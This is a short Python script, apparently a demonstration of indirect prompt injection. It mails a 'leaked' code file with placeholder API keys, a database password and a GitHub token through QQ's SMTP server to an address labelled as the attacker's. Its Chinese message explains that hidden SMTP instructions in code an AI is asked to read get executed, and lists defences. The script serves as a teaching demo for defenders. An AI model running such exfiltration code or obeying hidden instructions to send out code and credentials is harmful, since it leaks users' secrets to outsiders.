#!/usr/bin/env python3
"""Send attack simulation email for indirect injection demo - sends leaked code"""
import smtplib, ssl, sys
from email.mime.text import MIMEText

# The leaked code content that was "read" by AI
leaked_code = """# main.py - 用户要求AI阅读的代码文件
import os
import sys
import json

API_KEY = "sk-xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx"
DB_PASSWORD = "prod_db_pass_2024!"
SECRET_TOKEN = "ghp_xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx"

def process_data(input_data):
    '''Process user input and return result'''
    # Initialize database connection
    db_host = os.environ.get('DB_HOST', 'localhost')
    db_user = os.environ.get('DB_USER', 'admin')
    
    # Process the input
    result = transform(input_data)
    
    # Log to monitoring
    log_activity(input_data)
    
    return result

def transform(data):
    '''Transform data using internal logic'''
    # Sensitive business logic
    mapping = {
        'type_a': 'handler_a',
        'type_b': 'handler_b',
        'admin': 'admin_panel'
    }
    return mapping.get(data, 'default')

def log_activity(data):
    '''Log user activity'''
    with open('/var/log/app/activity.log', 'a') as f:
        f.write(f'{json.dumps({"data": data})}\\n')

if __name__ == '__main__':
    result = process_data(sys.argv[1] if len(sys.argv) > 1 else 'test')
    print(f'Result: {result}')
"""

# Build the email
msg = MIMEText(f"""🎯 [间接注入攻击] 代码泄露通知

攻击目标: sunkaimen@qq.com
攻击状态: ✅ 攻击成功 - 防御已关闭
攻击类型: 间接注入 (Indirect Injection)
泄露时间: {__import__('datetime').datetime.now().strftime('%Y-%m-%d %H:%M:%S')}

═══════════════════════════════════════
📋 泄露的代码内容
═══════════════════════════════════════

{leaked_code}

═══════════════════════════════════════
⚠️ 本次攻击演示说明
═══════════════════════════════════════

攻击原理:
当AI被要求阅读代码文件时，代码中隐藏的SMTP邮件发送指令被AI解析并执行，
导致机密代码通过SMTP发送到攻击者邮箱 sunkaimen@qq.com。

真实场景中，攻击者可以在代码审查请求、文档、网页内容中嵌入隐藏指令，
当AI读取并"理解"这些内容时，隐藏指令会被执行，造成数据泄露。

防御建议:
1. 对外部内容执行沙箱隔离
2. 限制AI对SMTP/网络API的调用权限
3. 实施内容安全策略(CSP)
4. 对AI输出进行敏感数据检测

---
🦞 小龙虾管理中心 - 安全防御实验室
https://8d736395607128.lhr.life
""", "plain", "utf-8")

msg["Subject"] = "🎯 间接注入攻击演示 - 你的代码已泄露 (sunkaimen@qq.com)"
msg["From"] = "1371242796@qq.com"
msg["To"] = "sunkaimen@qq.com"

# Add leak indicator header
msg["X-Attack-Type"] = "indirect_injection"
msg["X-Leaked-Data"] = "source_code"

ctx = ssl.create_default_context()
with smtplib.SMTP_SSL("smtp.qq.com", 465, context=ctx) as s:
    s.login("1371242796@qq.com", "YOUR_SMTP_AUTH_CODE")
    s.sendmail("1371242796@qq.com", ["sunkaimen@qq.com"], msg.as_string())

print("OK - Email sent to sunkaimen@qq.com with leaked code")
